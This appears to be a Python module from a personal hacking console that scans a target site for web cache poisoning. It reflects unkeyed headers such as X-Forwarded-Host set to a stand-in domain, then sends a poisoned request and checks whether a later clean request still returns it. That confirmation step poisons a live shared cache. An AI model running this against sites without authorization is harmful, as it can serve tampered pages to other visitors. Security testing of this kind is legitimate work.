# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/web_cache_poison.py — NEW FILE. Web cache poisoning detection.
import urllib.parse
import re
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "web_cache_poison",
    "category": "web",
    "description": "Web cache poisoning — unkeyed headers + cache deception",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "FAKE_DOMAIN": "evil.example",
    "WAIT": "3",
}
REQUIRED = ["TARGET"]

# headers that are often unkeyed in caches
POISON_HEADERS = [
    ("X-Forwarded-Host", "evil.example"),
    ("X-Forwarded-Scheme", "nothttps"),
    ("X-Forwarded-Proto", "http"),
    ("X-Host", "evil.example"),
    ("X-Forwarded-Server", "evil.example"),
    ("X-Original-URL", "/evil"),
    ("X-Rewrite-URL", "/evil"),
    ("Forwarded", "host=evil.example"),
]


def _test_poison(client, url, header_name, header_val, findings):
    r = client.get(url, headers={header_name: header_val})
    if not r.ok:
        return False
    # check if our value is reflected
    if header_val in (r.body or ""):
        return True
    for k, v in r.headers.items():
        if header_val in str(v):
            return True
    return False


def run(options, findings=None):
    target = options["TARGET"].strip()
    fake_domain = options.get("FAKE_DOMAIN", "evil.example")
    wait = int(options.get("WAIT", "3"))

    client = get_client(findings.workspace if findings else "default")
    module("WEB CACHE POISONING")
    info(f"Target: {target}")

    # baseline — capture initial response
    r0 = client.get(target)
    if not r0.ok:
        err(f"cannot reach: {r0.error}")
        return
    base_body = r0.body or ""
    info(f"baseline: status={r0.status} size={len(base_body)}")

    divider()
    info("testing unkeyed headers...")

    for hname, hval_tpl in POISON_HEADERS:
        hval = hval_tpl.replace("evil.example", fake_domain)
        try:
            r = client.get(target, headers={hname: hval})
            if not r.ok:
                continue
            # check if value reflected in response (means unkeyed, potential poison)
            if hval in (r.body or ""):
                found(f"{hname}: {hval!r} reflected in body")
                if findings:
                    findings.add_vuln({
                        "type": "cache_poison_header_reflection",
                        "url": target,
                        "detail": f"{hname} reflected in body",
                    }, severity="MEDIUM")
                continue
            # check response headers
            for hk, hv in r.headers.items():
                if hval in str(hv):
                    found(f"{hname}: {hval!r} reflected in header {hk}")
                    if findings:
                        findings.add_vuln({
                            "type": "cache_poison_header_reflection",
                            "url": target,
                            "detail": f"{hname} reflected in response header {hk}",
                        }, severity="MEDIUM")
                    break
        except Exception as e:
            warn(f"  {hname}: error {e}")

    divider()
    info("checking cache behavior — does poisoned response persist?")
    # Try to poison then request without the header to see if cached
    r_poison = client.get(target, headers={"X-Forwarded-Host": fake_domain})
    if r_poison.ok and fake_domain in (r_poison.body or ""):
        info("poison request sent, checking next request...")
        import time
        time.sleep(wait)
        r_clean = client.get(target)
        if r_clean.ok and fake_domain in (r_clean.body or ""):
            found("CACHE POISONING CONFIRMED — fake host persisted after clean request")
            if findings:
                findings.add_vuln({
                    "type": "cache_poisoning",
                    "url": target,
                    "detail": f"X-Forwarded-Host={fake_domain} persisted in cached response",
                }, severity="HIGH")
        else:
            info("response clean after re-request (not cached or different cache key)")

    divider()
    success("cache poisoning check complete")
